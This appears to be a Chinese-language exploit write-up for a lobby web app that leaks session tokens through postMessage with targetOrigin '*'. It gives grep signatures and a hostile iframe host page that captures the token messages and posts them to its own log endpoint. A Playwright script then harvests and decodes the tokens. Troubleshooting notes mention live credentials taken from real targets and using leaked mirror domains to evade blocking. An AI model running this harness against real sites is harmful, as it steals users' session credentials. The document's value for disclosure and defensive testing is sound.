# WG-lobby 大厅 SPA iframe 模式：postMessage(targetOrigin='*') 把 tokenInfos 外发给任意宿主页

## 1. 漏洞点（静态判据）

目标大厅 SPA 的 theme-0 启动包（`/assets/theme-0/chunk-closure-startup.<hash>.js`）：

```js
// Xn = (window.top !== window)：只有被 iframe 嵌入时才为 true
tT = ox({
  disabled: () => !Xn,
  sendMessage(e){ var t; (t = window.top) == null || t.postMessage(JSON.stringify(e), `*`) },
  registerMessage(e){
    let t = t => { e(t.data) };
    return window.addEventListener(`message`, t), () => window.removeEventListener(`message`, t)
  }
})
```

token 持久化 store 一变就全量下发（deep + immediate）：

```js
j(() => i.value, () => {
  i.value && tT(Zw.EVENT_UPDATE_TOKEN).send(
    { token: window.btoa(JSON.stringify(i.value)) },
    { merge: !1, fireAndForget: !0 })
}, { deep: !0, immediate: !0 })
```

要点：

- `sendMessage` 的第二个参数写死 `'*'`，没有拿 `document.referrer` / 白名单 / `location.ancestorOrigins` 做任何限制；
- `disabled: () => !Xn` 意味着**只在 iframe 里发**，顶层打开反而不发 —— 这正是攻击者用 iframe 而不是 window.open 的原因；
- `i.value` 是持久化 token store（localStorage 键 `web__lobby__persisted__token`，同名 cookie 也会被读入），内容形如：
  `{"tokenInfos":{"session_key":"...","jwt_token":"...","userkey":"...","created_time":1794...},"expiredUrlToken":"..."}`。

grep 判据（任一启动 chunk 里）：

```
grep -o 'JSON.stringify(e),`\*`'   chunk-closure-startup*.js   # 或 JSON.stringify(e),"*"
grep -o 'EVENT_UPDATE_TOKEN).send' chunk-closure-startup*.js
grep -o 'window.top!==window'      chunk-closure-startup*.js
```

三条同时命中即基本确定；再确认该文件内 `sendMessage` 附近没有 origin / ancestorOrigins 判断。

## 2. 前置条件

1. 目标大厅页可被第三方 iframe：`curl -sD- -o /dev/null https://<TARGET>/home/claim` 无 `X-Frame-Options`、无 `Content-Security-Policy`（`frame-ancestors`）。
2. 受害者在目标域已有持久化 tokenInfos（真实登录用户天然满足）。验证时不需要向 iframe 注入脚本，只要在浏览器 context 里给目标域种/预置该 cookie 或 localStorage 即可。
3. 一个任意源的宿主页，能接收 `message` 事件。

## 3. 验证页（放任意源，含 127.0.0.1）

```html
<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>verifier host</title></head>
<body>
<h3>cross-origin iframe postMessage token exfil verifier</h3>
<iframe id="victim" src="https://<TARGET>/home/claim" width="1000" height="700"></iframe>
<script>
window.__msgs = [];
window.addEventListener('message', function (e) {
  var d = (typeof e.data === 'string') ? e.data : JSON.stringify(e.data);
  window.__msgs.push({ts: Date.now(), origin: e.origin, data: d.slice(0, 4000)});
  try { fetch('/log', {method: 'POST', headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({origin: e.origin, data: d.slice(0, 4000)})}); } catch (x) {}
});
</script>
</body></html>
```

## 4. 驱动脚本（Playwright / 本机 Chrome）

```python
import json, os, time, base64, threading, http.server, socketserver
from playwright.sync_api import sync_playwright

WORK = "."                       # host.html 所在目录，日志也落这里
PORT = 18080
TARGET = "https://<TARGET>"
MARK = "VERIFY_MARK"             # 唯一标记，用来和返回值对账
PROXY = None                     # 需要出网代理时填 {"server": "http://ip:port", "bypass": "127.0.0.1,localhost"}

class H(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **kw): super().__init__(*a, directory=WORK, **kw)
    def do_POST(self):
        n = int(self.headers.get("Content-Length", "0"))
        with open(os.path.join(WORK, "msg_log.jsonl"), "ab") as f:
            f.write(self.rfile.read(n) + b"\n")
        self.send_response(204); self.end_headers()
    def log_message(self, *a): pass

socketserver.TCPServer.allow_reuse_address = True
srv = socketserver.TCPServer(("127.0.0.1", PORT), H)
threading.Thread(target=srv.serve_forever, daemon=True).start()

SEED = {"tokenInfos": {"session_key": MARK + "_SK", "jwt_token": MARK + "_JWT",
                       "userkey": MARK + "_UK", "created_time": int(time.time())},
        "expiredUrlToken": MARK + "_EXP"}

res = {"marker": MARK}
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, executable_path="/usr/bin/google-chrome",
                          args=["--no-sandbox", "--ignore-certificate-errors"])
    ctx = b.new_context(ignore_https_errors=True, proxy=PROXY,
                        user_agent=os.environ.get("UA", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"))
    # 模拟已登录受害者：只种目标域的持久化 token，不向 iframe 注入任何脚本
    ctx.add_cookies([{"name": "web__lobby__persisted__token", "value": json.dumps(SEED),
                      "domain": TARGET.split("//")[1], "path": "/",
                      "secure": True, "sameSite": "None", "httpOnly": False}])
    pg = ctx.new_page()
    pg.goto(f"http://127.0.0.1:{PORT}/host.html", wait_until="domcontentloaded", timeout=30000)
    for _ in range(16):                     # 等 SPA 启动包加载完并发消息
        time.sleep(5)
        fr = [f for f in pg.frames if TARGET.split("//")[1] in f.url]
        if fr:
            try:
                if len(fr[0].content()) > 50000: break
            except Exception:
                pass
    res["msgs"] = pg.evaluate("window.__msgs")
    dec = []
    for m in res.get("msgs") or []:
        try: d = json.loads(m.get("data") or "{}")
        except Exception: continue
        if d.get("type") == "EVENT_UPDATE_TOKEN":
            tok = (d.get("payload") or {}).get("token")
            try: raw = base64.b64decode(tok).decode("utf-8", "replace")
            except Exception as e: raw = "ERR:" + str(e)
            dec.append({"origin": m.get("origin"), "marker_hit": MARK in raw, "decoded": raw[:400]})
    res["token_events"] = dec
    res["msg_types"] = [json.loads(m["data"]).get("type") for m in res.get("msgs") or []
                        if (m.get("data") or "").startswith("{")]
    print(json.dumps(res, ensure_ascii=False, indent=1))
    ctx.close(); b.close()
srv.shutdown()
```

## 5. 判据（必须逐条对上）

1. 宿主页收到 `origin=https://<TARGET>` 的字符串消息，`type` 为 **`EVENT_UPDATE_TOKEN`**。
2. `payload.token` base64 解码后 `session_key` / `jwt_token` / `userkey` 与本轮种下的标记逐字一致（不要只看消息到了，必须解出字段）。
3. 同一 iframe 里随后观察业务请求头：`token: <session_key>`、`newjwt: <jwt_token>` —— 证明页面把这份 tokenInfos 当登录身份用，外泄即会话凭据外泄。
4. 阴性对照：顶层直接 `goto('https://<TARGET>/home/claim')` 时一条消息都收不到（`disabled:()=>!Xn`），这属正常；若同样收得到，说明还有其他广播层，回头再读 chunk。

## 6. 附带信息泄露（同批 '*' 广播）

同一宿主页还会收到（均 `origin=<TARGET>`、`targetOrigin='*'`）：

- `EVENT_UPDATE_LOBBY_DOMAIN`：`payload.lobby_domain` 是**该站全部镜像/备用域名清单**（含 IP:port 形式），可直接用于资产测绘与绕过封禁；
- `EVENT_UPDATE_LOBBY_OSS`：OSS/CDN 域（值本身是 base64）；
- `EVENT_PAGE_INSTALLED`、`EVENT_DESTROY_SKELETON_SCREEN`、`EVENT_SET_THEMECOLOR`、`EVENT_JPUSH_PARAMS`。

## 7. 失败常见原因

- **iframe 被挡**：响应出现 `X-Frame-Options` 或 `CSP frame-ancestors` → 此路不通，转 KB 784 的上行 onBroadcast 通道（window.open 直连）。
- **一条消息都没有**：先确认不是顶层打开（顶层被 `disabled` 关掉了）；再确认 iframe 真的完成了 SPA 启动（等 3–8s，`frame.content().length` 变大）。
- **只有非 token 消息**：受害者侧没有 tokenInfos（真实用户未登录）。种 cookie 时注意 `domain` 必须是目标域、`secure=true`、`sameSite=None`（跨站 iframe 下 SameSite=Lax 的 cookie 不会带）。
- **token 解不开**：`token` 是 `btoa(JSON.stringify(obj))`，不是 JWT；解出来是 JSON 而不是 header.payload.signature。
- **host 页 fetch 回环被拦**：从 https 页面访问 `http://127.0.0.1` 可能触发 local-network-access 限制；验证页直接放在 127.0.0.1 上最省事。
- **忘了脱敏**：真实目标抓到的 session_key/jwt_token 是活凭据，落盘/入库前要替换。

## 8. 影响与边界

被动泄露，不需要受害者点击（只要访问宿主页，且宿主页能 iframe 目标）。泄露的是**完整会话三元组**，页面自身就用它打业务 API。前提是受害者已登录，且该 tokenInfos 对应会话未过期。定级按「跨源会话凭据泄露」计 high。

## 9. 与 KB 784 的关系

784 是**反方向**：大厅 SPA 的全局 `message` 监听器 `onBroadcast → yS(type).emit()` 不校验 `e.origin`，攻击者可以**往里发**事件（清登录态 / 驱动 window.open / 疑似事件级 token 覆写）。
本条是**往外发**：`sendMessage` 写死 `'*'`，攻击者作为宿主页**被动收** tokenInfos。
两者同文件、可独立利用，服务端/前端修复也不同（784 补 `e.origin` 白名单，本条把 `'*'` 换成明确的父源或改走同源握手）。
